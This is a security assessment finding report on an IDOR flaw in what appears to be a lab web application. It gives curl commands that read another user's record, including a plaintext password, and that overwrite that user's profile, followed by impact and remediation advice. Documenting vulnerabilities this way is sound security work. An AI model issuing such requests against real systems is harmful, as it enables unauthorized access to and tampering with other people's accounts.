---
id: FIND-008
title: IDOR read and write on user/account objects (plaintext password disclosure)
severity: high
cvss: 8.2
category: idor
endpoint: GET /api/users/<id>, GET /api/account/<id>, GET/POST /api/v2/account/profile
verification_status: verified
verification_rationale: "Fresh positive reproduction f008_pos_users2.json returned bob's plaintext password bob123; f008_pos_write.json/f008_pos_readback.json confirmed unauthorized write. Negative control f008_neg_users999.json 404 and f008_neg_write.json rejected. IDOR read+write confirmed."
report_status: draft
---

# FIND-008 — IDOR (Read + Write) on User/Account Objects

## Summary
User and account objects are addressable by numeric `id`/`uid` with no
authorization check. Any caller can read any user (including plaintext
password) and update another user's profile.

## Proof string
Read: `GET /api/users/2` → `{"email":"bob@lab.local","id":2,"password":"bob123","role":"user","username":"bob"}`

Write: `POST /api/v2/account/profile` `{"uid":2,"email":"bob-pwned@lab.local","tier":"gold"}`
→ `{"ok":true,"profile":{"email":"bob-pwned@lab.local","id":2,"role":"user","tier":"gold","username":"bob"}}`

## Reproduction
```
curl -s http://host.docker.internal:5001/api/users/2
# → includes "password":"bob123"

curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"uid":2,"email":"bob-pwned@lab.local","tier":"gold"}' \
  http://host.docker.internal:5001/api/v2/account/profile
curl -s 'http://host.docker.internal:5001/api/v2/account/profile?uid=2'
# → email changed to bob-pwned@lab.local
```

## Evidence
- `findings/evidence/08_idor_users_2.json`
- `findings/evidence/08_idor_write_profile.json`
- `findings/evidence/08_idor_read_profile.json`

## Impact
Unauthorized read of other users' data including plaintext passwords, and
unauthorized modification of other users' profiles (integrity impact).

## Remediation
Derive the target user from the authenticated session/token, not from a
client-supplied id. Enforce object-level authorization on every read/write.
Never return password fields in API responses.

## Uncertainty
Confirmed by direct observation. Lab state was reset after testing.
